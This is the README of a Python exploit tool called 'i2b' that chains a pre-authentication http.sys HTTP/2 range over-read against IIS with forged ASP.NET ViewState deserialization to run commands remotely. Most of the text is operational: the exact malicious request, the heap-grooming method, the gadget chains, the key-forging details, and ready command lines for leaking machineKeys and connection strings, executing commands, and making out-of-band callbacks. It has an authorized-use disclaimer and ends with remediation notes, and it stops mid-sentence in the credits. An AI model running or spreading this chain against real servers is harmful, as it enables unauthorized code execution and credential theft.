# i2b: CVE-2026-145705 http.sys leak to ViewState RCE

`i2b.py` is a single-file Python tool that chains two stages against IIS on
Windows:

1. **Leak (pre-auth).** A malformed HTTP/2 multi-range request makes `http.sys`
   over-read past the end of a file buffer cached in the IIS worker process.
   i2b arranges for the application's `web.config` to be cached right behind
   such a buffer and reads its `<machineKey>` (`validationKey`,
   `decryptionKey`), connection strings and anything else in the file.
2. **RCE.** With the leaked keys it checks them against a live WebForms page,
   forges a valid `__VIEWSTATE` that carries a .NET deserialization gadget,
   and runs a command as the app pool identity. By default the command's
   output comes back **in the HTTP response itself**, so you don't need an
   exfil URL, a writable web root, a listener or an outbound connection.

```
 leak web.config ──► verify keys against a live page ──► forge __VIEWSTATE ──► POST ──► command output
 (HTTP/2 GETs only)   (read-only MAC/decrypt check)       (legacy or Framework45)        (in the same response)
```

> **Authorized use only.** Run this only against systems you own or have
> explicit written permission to test. The leak stage only sends GET requests,
> but it reads process memory and can expose credentials. The exec and chain
> modes run code on the target. Treat every output file as sensitive.

---

## Contents

- [Features](#features)
- [Quick start](#quick-start)
- [Modes](#modes)
- [Requirements and installation](#requirements-and-installation)
- [Usage examples](#usage-examples)
- [Sample run](#sample-run)
- [How the leak works](#how-the-leak-works)
- [How the RCE leg works](#how-the-rce-leg-works)
- [Safety interlocks](#safety-interlocks)
- [CLI reference](#cli-reference)
- [Output, JSON and exit codes](#output-json-and-exit-codes)
- [Tested environment and results](#tested-environment-and-results)
- [Troubleshooting](#troubleshooting)
- [Offline tests](#offline-tests)
- [Repository layout](#repository-layout)
- [Remediation notes](#remediation-notes)
- [Credits](#credits)

---

## Features

- **Fill-first heap placement.** The ordering was worked out with a debugger
  (cdb `!heap`) on the target. i2b sizes every vehicle without caching it,
  then caches the vehicles from smallest to largest so free heap space is used
  up. It pulls the target file once and sweeps the vehicles most likely to
  have the target behind them first. This works on both fresh and warm
  worker processes.
- **Vehicle discovery.** i2b reads static assets linked from the target pages
  and follows same-origin page links one level deep. The crawl is read-only
  and skips anything that looks like an action. It adds well-known
  CSS/JS/image paths, scoped to the application first.
- **Cache-busting.** A random query string on vehicle requests keeps them out
  of the `http.sys` kernel URI cache, so every static file (including images)
  takes the vulnerable user-mode path.
- **Adaptive sweep.** The over-read distance follows a ladder from 256 B up to
  almost the vehicle's own size. When a read lands on unmapped memory, i2b
  bisects between the last good read and the reset to recover the full
  readable reach.
- **Stale-copy handling.** A partial, evicted copy of `web.config` (header
  readable, key region decommitted) does not end the run. i2b only stops once
  a `validationKey` has actually been read.
- **Key check against the live app.** Each leaked `validationKey` is tested
  against the page's own `__VIEWSTATE` MAC, and each `decryptionKey` against
  its encrypted ViewState, before anything is sent. Both are read-only.
- **Both ViewState schemes, native Python.** Legacy (`Framework20SP1/SP2`,
  MAC with a generator modifier) and **Framework45** (always encrypted, with
  SP800-108 purpose-derived keys, AES or 3DES). No mono and no ysoserial.net
  are needed.
- **In-band command output.** The default gadget
  (`TextFormattingRunProperties` → XAML) writes the command's stdout and
  stderr into the exploit POST's own response, between random markers.
- **Run-once guarantee.** A command that has started is never fired again.
  The automatic fallback to the blind `TypeConfuseDelegate` gadget only
  happens when the in-band gadget provably launched nothing.
- **JSON reports** with per-vehicle placement, probe and sweep details, every
  finding, and the exec outcome.

## Quick start

```bash
python3 -m venv .venv && .venv/bin/pip install -r requirements.txt

# Full pre-auth chain: leak the keys, verify them, run a command, print its output
.venv/bin/python i2b.py https://target.example/ --page /contact.aspx \
    -c 'whoami /user & hostname' --insecure
```

`--page` must be an ASP.NET WebForms page of the application whose
`web.config` you want; it has to emit a `__VIEWSTATE`. `--insecure` disables
TLS certificate checks (lab or self-signed certificates).

## Modes

There are no subcommands; the mode follows from the flags you pass:

| Flags | Mode | What it does | Sends |
|---|---|---|---|
| *(neither `--validation-key` nor `-c`)* | **leak** | Places the target behind a vehicle, sweeps, and dumps `validationKey`, `decryptionKey`, connection strings and file regions. `--verify-page` also checks leaked keys against a live page. | GETs (HTTP/2) |
| `--validation-key` | **check** | Checks a *known* key (and `--decryption-key`) against the page's `__VIEWSTATE` and reports the signing scheme. Fires nothing. | 1 GET |
| `--validation-key` + `-c` | **exec** | Checks the keys, forges the ViewState, POSTs it, and prints the command's output. | GET + 1 POST (2 on fallback) |
| `-c` alone | **chain** | Runs leak, checks every leaked key candidate against `--page`, then runs exec with the first pair that verifies. | GETs + 1 POST (2 on fallback) |

`--blob FILE` can stand in for `-c` in exec and chain. `--probe` only checks
whether the target speaks HTTP/2. `--inspect B64` decodes a ViewState offline.

## Requirements and installation

- **Python 3.10+**
- **[`h2`](https://pypi.org/project/h2/)**, the HTTP/2 client, for the leak
  and chain modes.
- **[`cryptography`](https://pypi.org/project/cryptography/)** for
  Framework45 pages (encrypted ViewState) in check, exec and chain.
- check and exec against a *legacy* page run on the standard library alone.

```bash
python3 -m venv .venv
.venv/bin/pip install -r requirements.txt
# or, on Debian/Kali:  sudo apt install python3-h2 python3-cryptography
```

Optional: the `--harness` path uses an external mono build of ysoserial.net.
You never need it, because both gadgets are generated natively. See
[Optional: external harness](#optional-external-harness).

**What the target needs:**

| Stage | Requirement |
|---|---|
| Leak | HTTP/2 on IIS with a vulnerable `http.sys`. At least one static file of **4 to 256 KB**, served without content encoding and **from the same app pool as the target `web.config`**. |
| RCE | A WebForms page that emits `__VIEWSTATE`. An explicit `<machineKey>` in the leaked config. No `ViewStateUserKey` tied to the session. |
| In-band output | `Microsoft.PowerShell.Editor` in the GAC (Windows PowerShell ISE: on Server *with Desktop Experience*, not on Server Core) and the WPF XAML reader. Without them, use `--gadget auto` (default; falls back) or `tcd`. |

## Usage examples

```bash
# --- leak ---------------------------------------------------------------
# leak web.config of the root application; verify any key against a page
python3 i2b.py https://target.example/ --verify-page /contact.aspx --insecure

# leak a sub-application's config; save the JSON report (contains secrets!)
python3 i2b.py https://target.example/app/ --file web.config \
    --verify-page /app/default.aspx --json leak.json --insecure

# pin the vehicle (a static file of 4-256 KB inside the same app pool)
python3 i2b.py https://target.example/app/ --vehicle /app/static/app.js --insecure

# other files and markers; save every extracted region and raw tail
python3 i2b.py https://target.example/ --file web.config,App_Data/settings.xml \
    --save-file regions.txt --save-leak tails.bin --insecure

# is HTTP/2 even available?
python3 i2b.py https://target.example/ --probe --insecure

# --- check (read-only) --------------------------------------------------
python3 i2b.py https://target.example/ --page /contact.aspx \
    --validation-key <HEX> --decryption-key <HEX> --insecure

# --- exec: output is printed (in-band gadget, default) -------------------
python3 i2b.py https://target.example/ --page /contact.aspx \
    --validation-key <HEX> --decryption-key <HEX> \
    -c 'whoami /all & ipconfig' --insecure

# long-running command: let the request wait up to 120 s for it
python3 i2b.py https://target.example/ --page /contact.aspx \
    --validation-key <HEX> --decryption-key <HEX> \
    -c 'systeminfo' --wait 120 --insecure

# --- chain: leak -> verify -> exec ---------------------------------------
python3 i2b.py https://target.example/ --page /app/default.aspx -c 'whoami' --insecure

# --- blind gadget, confirmed out of band ---------------------------------
python3 i2b.py https://target.example/ --page /app/default.aspx \
    --validation-key <HEX> --gadget tcd \
    -c 'nslookup %USERNAME%.<your-oob-domain>' --insecure

# blind gadget + file exfil (only works if the pool can write a served path)
python3 i2b.py https://target.example/ --page /app/default.aspx \
    --validation-key <HEX> --gadget tcd \
    -c 'whoami > C:\inetpub\wwwroot\app\o_8f3a.txt' \
    --exfil-url https://target.example/app/o_8f3a.txt --insecure

# forge only: print the __VIEWSTATE, do not send it
python3 i2b.py https://target.example/ --page /contact.aspx \
    --validation-key <HEX> --decryption-key <HEX> -c 'whoami' --print-viewstate --insecure

# offline: inspect a captured ViewState
python3 i2b.py x --inspect '/wEPDwUKLTk...'
```

Commands run as `cmd /c <command>`, so `&`, `|`, `>` and `%VAR%` work as they
would at a `cmd` prompt. Quote the whole `-c` argument for your local shell.

## Sample run

A trimmed chain run from the lab, with the host and secrets redacted. The
target is a Framework45 root application with an 83 KB `web.config`:

```
$ python3 i2b.py https://target.example/ --page /contact.aspx -c 'whoami /user /fo list' --insecure
[*] mode: chain
[*] chain: application base from --page: /
[*] i2b leak (CVE-2026-145705) — target.example:443 (TLS/h2)
[*] Assets linked from 6 page(s) (/, /contact.aspx, /default.aspx, ...): ['/favicon.ico', '/css/vendor.min.css', ...]
[*] Request candidates: ['/WEB~1.CON', '/WEB~2.CON', '/web.config']
[-] /css/style.css: unsuitable (HTTP 404)
    ...
[*] Fill order, smallest first (10 vehicle(s); the last is cached right before the pull):
    /favicon.ico (4 KB), /images/logo.png (5 KB), ..., /images/hero.jpg (125 KB), /css/vendor.min.css (132 KB)
[+] Vehicle: /images/team.jpg (58029 bytes, 56 KB) — cached [200, 200]
    probe N=2048: 1% zero-filled behind -> another allocation behind; TARGET MARKER ALREADY BEHIND IT
[*] The target is already cached behind /images/team.jpg; sweeping it
    [+] connectionString at tail+2102: Data Source=...;Password=<redacted>
    [i] Part of the target is behind /images/team.jpg but no validationKey is readable: likely a
        stale copy freed when the file cache evicted it ... Continuing to a fresh pull
    ...
    [*] All 10 vehicle(s) cached (last: /css/vendor.min.css); pulling the target now
    GET /WEB~1.CON x2 -> [404, 404]
[*] Sweeping /css/vendor.min.css for the target
[*] Sweeping /images/hero.jpg for the target
[!] Exact stale-count primitive: bytes 124637-124635/128733; scanning only the final 124637-byte out-of-bounds tail
    [+] machineKeyElement at tail+71068: <machineKey validationKey="<redacted>" decryptionKey="<redacted>" ...>
    [+] validationKey at tail+71080: <redacted>
    [+] decryptionKey at tail+71225: <redacted>
    Sweep statistics: 15 requests — 15x 206 (15x exact wrapped, ...), 0x RST, 0x connection errors
[!] Leaked validationKey VERIFIED against /contact.aspx: it reproduces the application's own
    __VIEWSTATE MAC (Framework45; HMACSHA256 over the encrypted ViewState, key derived via SP800-108-CTR/HMACSHA512).
[+] chain: validationKey <redacted>… VERIFIED (framework45 / HMACSHA256 / context=/|CONTACT_ASPX / key_length=64 / prf=sha512)
[+] chain: decryptionKey <redacted>… VERIFIED
[*] in-band gadget: TextFormattingRunProperties -> XAML, runs cmd /c 'whoami /user /fo list'; ...
[*] encrypted (AES) + signed framework45/HMACSHA256 (context=/|CONTACT_ASPX, kl=64)
[*] POST -> HTTP 200, 203 bytes
[+] Command executed; output returned in-band (153 chars):

USER INFORMATION
----------------

User Name: iis apppool\defaultapppool
SID:       S-1-5-82-...
```

Log prefixes: `[*]` progress, `[+]` success or finding, `[!]` important
event, `[i]` explanation, `[-]` failure or skip.

---

## How the leak works

### The primitive

For each vehicle (a cached static file of `size` bytes) i2b sends:

```
GET /css/site.css?<random>      (HTTP/2)
Range: bytes={size}-,{N}-
```

The first range is unsatisfiable (it starts at EOF). The vulnerable range
builder in `http.sys` gets the second part wrong. The 206 multipart response
contains a part with a wrapped `Content-Range: bytes N-(N-2)/size`. Its body
is the vehicle from offset `N` to the end, followed by **`N` bytes read past
the end of the cached buffer**.

i2b only trusts a part whose prefix matches `vehicle[N:]` exactly. It then
scans only the final `N` out-of-bounds bytes, so content from the file itself
can never produce a false finding. A stream reset (RST) at distance `N` means
the read crossed into uncommitted memory. A clean single-part 206 means the
request took a non-vulnerable path (the kernel URI cache, or a patched host).

### Vehicles

A usable vehicle:

- is **4 KB to 256 KB**. Below 4 KB the exploit is refused (small-buffer
  path); above 256 KB the file isn't kept in the IIS file cache.
- is served with **identity encoding**, with a `Content-Length` that matches
  and the same bytes on two fetches.
- is served by the **same worker process (app pool) as the target
  `web.config`**. Memory of another pool is unreachable.

Candidates are tried in this order:

1. **Pinned:** `--vehicle` replaces everything else.
2. **Discovered:** the target URL and `--page` are fetched. The tool collects
   `<link href>`, `<script src>`, `<img src>`, `<source src>` and inline
   `url(...)` assets, then follows up to `--crawl N` (default 10) same-origin
   page links one level deep.
   - Only plain page links are followed: no query strings, nothing matching
     `logout`, `delete`, `reset` and similar.
   - Assets that only one page uses are often the winners. In the lab that was
     an image linked only from `/about.aspx`.
3. **Well-known names** (`/css/site.css`, `/Scripts/bootstrap.js`,
   `/iisstart.png`, …), scoped under the application base first, then at the
   root.

Assets inside the application come before those outside it. Unlinked (likely
cold) files come before linked ones.

**Cache-busting** (on by default; `--no-cachebust` turns it off) appends a
random query string to every vehicle request. Responses in the `http.sys`
kernel URI cache, typically images and small files, are answered by a
non-vulnerable path. The unique URL forces every request through the
user-mode range builder.

### Heap model (verified in the debugger)

The engine is built on this placement model. It was verified with cdb `!heap`
on Windows Server 2022 build 20348.405:

- The IIS user-mode file cache keeps file contents in **its own growable,
  non-LFH NT heap** inside `w3wp.exe`.
- A file's contents are allocated on its **second** request. A single GET,
  HEAD or 1-byte range request allocates nothing.
- The target (`web.config`, requested by its 8.3 short name `WEB~1.CON`,
  which IIS caches *before* rejecting the short name with a 404) is allocated
  **once**, on the pull. It goes into the **first free space that fits**;
  otherwise it is carved at the **frontier**, right behind the newest
  allocation.
- The heap's first segment is small (64 KB reserved). In a fresh worker about
  58 KB of it is still free, behind blocks cached at startup such as the 404
  page.
  - A target smaller than that fills the gap and lands behind no vehicle (lab:
    a 33 KB `web.config`).
  - A larger target goes to the frontier (lab: an 83 KB `web.config`).
- The file cache **evicts idle entries**. A freed block keeps only its first
  page(s) committed. That leaves **stale partial copies**: the start of the
  config is readable, but any read that reaches the `<machineKey>` resets.

### Fill-first placement

`execute_target_plan` turns that model into four steps:

1. **Size** every candidate with one 1-byte range request, which allocates
   nothing. 404s and files outside 4 to 256 KB are dropped here and never
   cached.
2. **Fill.** Cache every vehicle, **smallest first**.
   - Small vehicles use up leftover free space, so the largest one is carved
     last, at the frontier.
   - Each vehicle is **probed** with one over-read (`N=2048`) right after it
     is cached:
     - Over 90% zeros or an RST directly behind it: **frontier** signature,
       the vehicle was just carved at the end of the heap.
     - A target marker already behind it (cached by an earlier visitor or
       run): that vehicle is swept immediately.
3. **Pull** the target once (`GET /WEB~1.CON`, `/WEB~2.CON`, `/web.config`,
   twice each; all return 404).
4. **Sweep** in rank order. Within each tier the largest vehicle goes first:
   1. large vehicles (≥16 KB) with a frontier signature
   2. other large vehicles
   3. small vehicles (<16 KB)

   A vehicle reads at most `size − 4 KB` past its end, and the `machineKey`
   usually sits well into `web.config`. So big vehicles are both the most
   likely to sit in front of the target and the only ones that can reach far
   enough.

The run stops at the first sweep that recovers a `validationKey`. A stale
copy without a key never ends the run: the pull still happens and that
vehicle is swept again afterwards.

### Sweep and reach bisection

Each sweep walks the ladder
`256, 512, 1K, 2K, 3K, 4K, 6K, 8K, 10K, 12K, 16K, 24K, 32K, 64K, 128K`
(distances below the vehicle size). It then extends to `size − 4096`, because
the key can sit tens of KB past a large vehicle.

When a clean read is followed by an RST more than one page further on, i2b
**bisects** between them at 4 KB (page) granularity, with at most 6 extra
requests. That recovers the furthest readable distance (`reach` in the JSON).
Two clean single-part 206s in a row stop a sweep early: the vehicle is on the
non-vulnerable path.

### What is extracted

Only the validated out-of-bounds tail is scanned for:

- `<machineKey …>`
- `validationKey` and `decryptionKey` (hex)
- `connectionString` values
- `<configuration` and `configSource` references
- the expected markers of each `--file`, or `--expect TEXT`

Every `validationKey` is then checked read-only against `--verify-page` (or
`--page`): it must reproduce the page's own `__VIEWSTATE` MAC.

---

## How the RCE leg works

### 1. Scheme detection (read-only)

The page is fetched and its `__VIEWSTATE` and `__VIEWSTATEGENERATOR` are
parsed. i2b tries to reproduce the observed MAC with the key:

| Scheme | MAC construction tried |
|---|---|
| **legacy** (`Framework20SP1/SP2`) | `HMAC(validationKey, payload ‖ modifier)`. The modifier comes from the generator (LE32, BE32, decimal UTF-16, signed decimal UTF-16, or empty). Algorithms: SHA1, HMACSHA256/384/512, MD5. |
| **Framework45** | `HMAC(K, IV ‖ ciphertext)`, where `K = SP800-108-CTR(validationKey, "WebForms.HiddenFieldPageStatePersister.ClientState", "TemplateSourceDirectory: /DIR" ‖ "Type: PAGE_ASPX")`. PRF is HMACSHA512 or HMACSHA256; key length is the key's own, 32 or 64. |

The match tells i2b exactly how to re-sign, so nothing about
`compatibilityMode` is assumed. For Framework45 the `decryptionKey` (AES, or
3DES with `--decryption-alg 3DES`) must also decrypt the page's own ViewState
to an ObjectStateFormatter stream (`FF 01`) before anything is sent.

### 2. Forging

- **Gadget:** a raw BinaryFormatter (MS-NRBF) stream, built natively in
  Python (see below).
- **OSF wrap:** `FF 01 | 0x32 (Token_BinarySerialized) | 7-bit length | blob`.
- **legacy:** `payload ‖ HMAC(validationKey, payload ‖ modifier)`.
- **Framework45:** `IV ‖ CBC-encrypt(K_enc, payload) ‖ HMAC(K_val, IV ‖ CT)`,
  with purpose-derived encryption and validation keys.

The POST copies the page's form: `__EVENTVALIDATION`, the generator and every
named input. The gadget fires while ViewState is deserialized, before any
page logic runs.

### 3. Gadgets (`--gadget`)

| Gadget | What it does | Output | Needs |
|---|---|---|---|
| `auto` *(default)* | `xaml`; if that provably launched nothing, one fallback POST with `tcd` | in-band, or blind after a fallback | — |
| `xaml` | `TextFormattingRunProperties` → `XamlReader.Parse` → `ObjectDataProvider` chain | **in the POST response** | `Microsoft.PowerShell.Editor`, WPF |
| `tcd` | `TypeConfuseDelegate`: `SortedSet<string>` with a confused `Comparison<string>` that calls `Process.Start("cmd", "/c <command>")` | blind (OOB callback or `--exfil-url`) | — |

`--rawcmd` (no `cmd /c` prefix), `--blob FILE` (pre-made blob) and
`--harness` (external generator) all imply `tcd`.

#### In-band output, step by step

The XAML is a `ResourceDictionary` of `ObjectDataProvider`s, which WPF runs in
document order on the request thread:

```
Response = HttpContext.Current.Response
Response.Write("I2B-<rand>-BEGIN"); Response.Flush()      # reaches the client first
File.WriteAllText(C:\Windows\Temp\i2b_<rand>.tmp, "")
Process.Start("cmd", "/c cmd /c <command, ^-escaped> > \"tmp\" 2>&1").WaitForExit(--wait)
Response.WriteFile(tmp, true)
Response.Write("I2B-<rand>-END"); Response.Flush()
File.Delete(tmp); Response.End()
```

- The response is an HTTP 200 that carries the command's stdout and stderr
  between per-run random markers. No writable web root, extra port or
  outbound connection is involved.
- `Response.End()` stops the page from rendering. The temp file is removed
  afterwards.
- The command runs as `cmd /c cmd /c <command>`. Every cmd metacharacter
  (`^ & | < > ( ) "`) is escaped with `^` for the outer shell, so the inner
  shell receives your command verbatim, with the same semantics as `tcd`. The
  outer redirection captures everything, including the output of every part
  of `a & b`.

**Run-once guarantee.** Everything the gadget depends on is exercised
*before* the command starts, and the begin marker is flushed before the
command starts. The response therefore shows exactly what happened:

| Response contains | Meaning | i2b does |
|---|---|---|
| BEGIN … END | command ran; output between the markers | prints it, exit 0 |
| BEGIN, no END | command **started** but outlived `--wait` (it still holds the temp file, so `WriteFile` failed) | reports it, **never re-fires**; output keeps collecting in the temp file (left behind) |
| no BEGIN, MAC failure | ViewState rejected; nothing ran | exit 1 |
| no BEGIN, otherwise | gadget failed before launching (e.g. no `Microsoft.PowerShell.Editor` on Server Core) | `auto`: one `tcd` POST (blind); `xaml`: exit 1 |

The in-band POST's timeout is `max(--timeout, --wait + 15)`.

#### Optional: external harness

`genblob.cs` and `build_harness.sh` build a mono wrapper around
ysoserial.net's `TypeConfuseDelegate` generator (`--harness`). It is kept for
cross-checking only; the native generator produces the same gadget.

To build it, place a ysoserial.net release (`ysoserial.exe` and its DLLs) in
`harness/`, install mono (`sudo apt install mono-mcs`), and run
`./build_harness.sh`. The harness binaries are **not** tracked in git (see
`.gitignore`).

---

## Safety interlocks

- **No blind firing.** exec and chain refuse to POST unless the
  `validationKey` reproduces the page's MAC and, for Framework45, the
  `decryptionKey` decrypts the page's ViewState. `--force` overrides this; the
  delivery will almost certainly fail.
- **Run-once.** A started command is never re-sent (see the table above). The
  fallback only happens when the in-band gadget launched nothing.
- **Stale exfil.** With `--exfil-url`, i2b refuses to fire if the URL already
  returns content, which would fake a success. `--force` overrides this.
- **Read-only leak and crawl.** The leak stage sends only GET requests
  (including range and 1-byte size probes). The crawl never follows query
  strings or action-like links.
- **Bounded traffic.** Each vehicle costs one size probe, two caching GETs,
  one placement probe and at most 22 sweep reads: the 15-step ladder, one
  extended read and up to 6 bisection reads. Bodies are capped by
  `--max-body`.

## CLI reference

```
python3 i2b.py TARGET [options]
```

`TARGET` is the base URL, e.g. `https://host/` or `https://host/app/`. Its
path is the application base for the leak (`web.config` is looked up there).
In chain mode the base is taken from `--page`.

**Leak options**

| Option | Default | Description |
|---|---|---|
| `--file PATH[,PATH...]` | `web.config` | file(s) to leak, relative to the application base. 8.3 short names (`WEB~1.CON`, `WEB~2.CON`) are tried first. |
| `--shortname NAME` | `WEB~1.CON` | explicit 8.3 name (e.g. if 8.3 index 2 or a different name applies) |
| `--vehicle PATH` | discovered | pin one vehicle (static file, 4–256 KB, same app pool) |
| `--expect TEXT` | per file type | marker that must appear in an out-of-bounds tail |
| `--verify-page PATH` | — | WebForms page used to verify leaked keys (alias: `--page`) |
| `--crawl N` | `10` | follow up to N same-origin page links (one level) for vehicles; `0` = seed pages only |
| `--no-cachebust` | off | don't append a random query string to vehicle requests |
| `--save-file FILE` | — | save each extracted file region (one file per sample) |
| `--save-leak FILE` | — | save each raw validated out-of-bounds tail |
| `--json FILE` | — | write the full result as JSON (**contains secrets**) |
| `--probe` | — | only check whether the target speaks HTTP/2 |
| `--verbose` | — | log every sweep request and multipart part |

**RCE options**

| Option | Default | Description |
|---|---|---|
| `-c, --command CMD` | — | command, run as `cmd /c CMD`. With `--validation-key`: exec. Alone: chain. |
| `--page PATH` | — | WebForms page to check against, forge for and deliver to (required for check, exec and chain) |
| `--validation-key HEX` | — | known `validationKey`. Alone: check. With `-c`: exec. |
| `--decryption-key HEX` | — | known `decryptionKey` (required for Framework45 pages) |
| `--decryption-alg {AES,3DES}` | `AES` | `machineKey` decryption algorithm |
| `--gadget {auto,xaml,tcd}` | `auto` | see [Gadgets](#3-gadgets---gadget) |
| `--wait SECONDS` | `30` | in-band: how long the request waits for the command |
| `--exfil-url URL` | — | GET this URL after delivery to fetch output (blind gadget) |
| `--rawcmd` | — | run `CMD` as `<exe> <args>` without `cmd /c` (implies `tcd`) |
| `--blob FILE` | — | send a pre-made BinaryFormatter blob (implies `tcd`) |
| `--harness PATH` | — | build the `tcd` blob with an external mono `genblob.exe` |
| `--scheme {legacy,framework45}` | auto | force the signing scheme |
| `--validation-alg ALG` | `HMACSHA256` | MAC algorithm when forcing a scheme without a live match |
| `--generator HEX` | from page | `__VIEWSTATEGENERATOR` (legacy MAC modifier) |
| `--print-viewstate` | — | print the forged `__VIEWSTATE` instead of sending it |
| `--force` | — | send even if the keys don't verify against the page |

**Shared options**

| Option | Default | Description |
|---|---|---|
| `--insecure` | off | disable TLS certificate verification |
| `--timeout SEC` | `15` | per-request timeout (the in-band POST uses `max(timeout, wait+15)`) |
| `--max-body BYTES` | `1048576` | maximum buffered response body (at least 589824) |
| `--inspect B64` | — | offline: decode a ViewState's OSF header and exit |

## Output, JSON and exit codes

### JSON (`--json FILE`)

> The report contains leaked secrets in clear text (`leaks`, `findings`,
> `file_regions`). Store it accordingly.

**Leak result** (leak mode; also the top level in chain mode):

| Key | Meaning |
|---|---|
| `vulnerable_signature` | at least one exact wrapped out-of-bounds part was observed |
| `target_marker_observed` | an expected marker of the target file was read |
| `viewstate_signing_key_verified` | a leaked `validationKey` reproduced the page's MAC |
| `leaks` | `{name: [values]}`: `validationKey`, `decryptionKey`, `machineKeyElement`, `connectionString`, … |
| `findings` | every hit with vehicle, `n` and offset in the tail |
| `file_regions`, `file_region_samples` | printable regions of the target file around each marker |
| `key_validation` | per-key verification records (scheme, algorithm, KDF, modifier) |
| `discovered_assets` | vehicles found by the crawl |
| `fill_order` | vehicles in caching order (smallest first) |
| `target_pulled_behind` | the last vehicle cached before the pull |
| `last_frontier_vehicle` | the last vehicle with a frontier probe signature |
| `vehicles_tried[]` | per vehicle: `size`, `cache_statuses`, `probe` (`outcome`, `zero_ratio`, `frontier`, `target`), `placement` (pull statuses), `sweep` (`reqs`, `ok206`, `stale`, `reset`, `single`, `bisect`, `reach`, …), `reason` if unusable |
| `samples` | per validated tail: vehicle, `n`, length and SHA-256 (plus file paths with `--save-*`) |
| `trial_inconclusive`, `inconclusive_reason` | set when a connection error stopped the run |

**Exec result** (exec mode at the top level; under `chain_exec` in chain mode):

| Key | Meaning |
|---|---|
| `scheme` | `legacy` or `framework45` |
| `gadget` | gadget actually delivered last (`xaml`, `tcd`, `blob`) |
| `fallback_from` | `"xaml"` if `auto` fell back to `tcd` |
| `output` | in-band command output (`""` if it printed nothing; `null` if none came back) |
| `inband_started` | `true` if the command started but its output didn't come back (`--wait` exceeded) |
| `post_status`, `posted`, `signed_bytes` | delivery details |
| `exfil` | body fetched from `--exfil-url` |

In chain mode, `chain_verified_key_prefix` holds the first 16 hex digits of
the key that was used.

### Exit codes

| Code | Meaning |
|---|---|
| `0` | **leak:** primitive confirmed (check `leaks` for the key). **check:** keys verified. **exec/chain:** output returned, command started (`--wait` exceeded), or blind delivery accepted. |
| `1` | not achieved: no primitive, keys didn't verify, ViewState rejected, no key leaked (chain), or `--gadget xaml` without output |
| `2` | usage error; leak mode also returns 2 when the target has no HTTP/2 |
| `130` | interrupted |

---

## Tested environment and results

Lab target:

- Windows Server 2022 build 20348.405 (vulnerable), IIS 10, .NET Framework
  4.8 (release 528449), HTTPS with HTTP/2.
- A fake company website as the root application (DefaultAppPool,
  Framework45, `customErrors` on) and a separate sub-application in its own
  app pool (legacy scheme).
- Static assets from 4 to 132 KB.
- `web.config` sizes of 33 KB and 83 KB, each with an explicit `machineKey`.

| Scenario | Result |
|---|---|
| 33 KB `web.config`, fresh and warm workers (pre-cached assets, vehicles cached in other orders) | **8/8** (fresh worker 3/3) |
| 83 KB `web.config`, same matrix | **7/7**, plus 4/4 after the final changes |
| Sub-application in its own app pool, pinned in-app vehicle | key leaked and verified |
| In-band exec, Framework45 page (`whoami`, `ver`, hostile metacharacters) | output returned |
| In-band exec, legacy page | output returned |
| Full pre-auth chain (leak → verify both keys → in-band `whoami /user`) | output returned, exit 0 |
| `auto` with the in-band gadget unavailable | one fallback `tcd` POST, command ran once |
| Command outliving `--wait` | reported as started, not re-fired, ran once |
| `tcd` + `--exfil-url` on a pool with write access | output retrieved |

The placement model was checked against the live heap with cdb (`!heap`).
Sweeping large vehicles first cut the requests needed per run in
the warm scenarios by about 15% (for example 57 → 49 and 41 → 35).

## Troubleshooting

| Symptom | Likely cause and what to do |
|---|---|
| `No HTTP/2 to the target` | HTTP/2 is disabled, or a proxy or CDN terminates TLS. The tool prints an HTTP/1.1 counter-probe, including `Alt-Svc` and `Via` hints. HTTP/3 isn't covered. |
| Every trigger is a clean single-part 206 | non-vulnerable path: patched `http.sys`, or `--no-cachebust` with kernel-cached files |
| Primitive confirmed, target marker never seen | placement. The config was already cached somewhere else (a busy, warm worker), or it fit a gap behind a non-vehicle block. Retry after the pool recycles or idles out, add vehicles (`--crawl`, `--vehicle`), and prefer large in-app files. |
| Config header and connection strings read, but no `machineKey` | a stale, partly decommitted copy. i2b keeps going with a fresh pull automatically. If it persists, retry after a recycle. |
| `Vehicle is outside the target application` warning | the target lives in its own app pool. Pin `--vehicle /app/<static file 4–256 KB>`. |
| `web.config` has no explicit `machineKey` | auto-generated keys live in the registry or LSA, not in the file. The leak still yields connection strings and app settings, but there's no ViewState key. |
| `NO MATCH` in check | wrong key, a different application path, `ViewStateUserKey` in use, or a page without a MAC'd ViewState |
| `Page uses Framework45 (encrypted ViewState)` | add `--decryption-key` (usually leaked next to `validationKey`); try `--decryption-alg 3DES` |
| `auto` fell back to `tcd` | `Microsoft.PowerShell.Editor` or WPF is missing (Server Core). Confirm execution out of band. |
| `The command STARTED ... Not re-firing` | it ran longer than `--wait`. Re-run *a new command* with a larger `--wait`; the original output collects in `C:\Windows\Temp\i2b_<rand>.tmp`. |
| `--exfil-url` never returns content | the pool identity (`IIS APPPOOL\<pool>`) usually can't write the web root. Use the in-band gadget. |
| HTTP 200 instead of 500 after a `tcd` delivery | `customErrors` redirects errors to a friendly page. That's expected and still a successful delivery. |

## Offline tests

The offline suite needs no network and no target. It covers the placement
engine, bisection, discovery and crawl, the in-band gadget encoding and
escaping, and the exec and fallback decision logic against a mocked server:

```bash
tests/run_all.sh                 # or: PYTHON=.venv/bin/python tests/run_all.sh
```

| Test | Covers |
|---|---|
| `test_engine.py` | fill-first order, single pull, sweep ranking, stale-copy continuation, size-probe rejects, inconclusive handling |
| `test_bisect.py` | reach bisection (granularity, cap, gap rules, error surfacing), single-part early stop |
| `test_discovery.py` | same-origin resolution, asset discovery from a real page fixture, vehicle ordering |
| `test_crawl_reach.py` | one-level crawl, unsafe-link filtering, extended sweep reach |
| `test_inband.py` | byte-exact gadget encoding, XAML well-formedness for hostile commands, `^`-escaping round trip, marker parsing, all auto, xaml and tcd decision paths |

## Repository layout

```
i2b.py              the tool: leak engine, forging engine, gadgets, CLI (single file)
requirements.txt    h2, cryptography
tests/              offline test suite (run_all.sh) + fixtures/ (fake-site HTML)
genblob.cs          optional mono harness source (ysoserial.net TypeConfuseDelegate wrapper)
build_harness.sh    builds harness/genblob.exe against a local ysoserial.net copy
harness/            (untracked) ysoserial.net binaries for --harness
```

## Remediation notes

- Apply the Microsoft security update for CVE-2026-145705 (`http.sys`).
- **Rotate every `machineKey`** on systems that were exposed. Patching stops
  the leak, but it can't un-leak a key that was already read.
- Rotate any credentials found in `web.config` (connection strings, app
  settings).
- Defense in depth:
  - Keep `machineKey` out of `web.config` (protected configuration, or
    auto-generated per-application keys).
  - Set `ViewStateUserKey` on authenticated pages.
  - Remove Windows PowerShell ISE where it isn't needed.
  - Monitor for `w3wp.exe` spawning `cmd.exe`.

## Credits

- **IIS2Bleed**, the original proof-of-concept for the `http.sys` multi-range
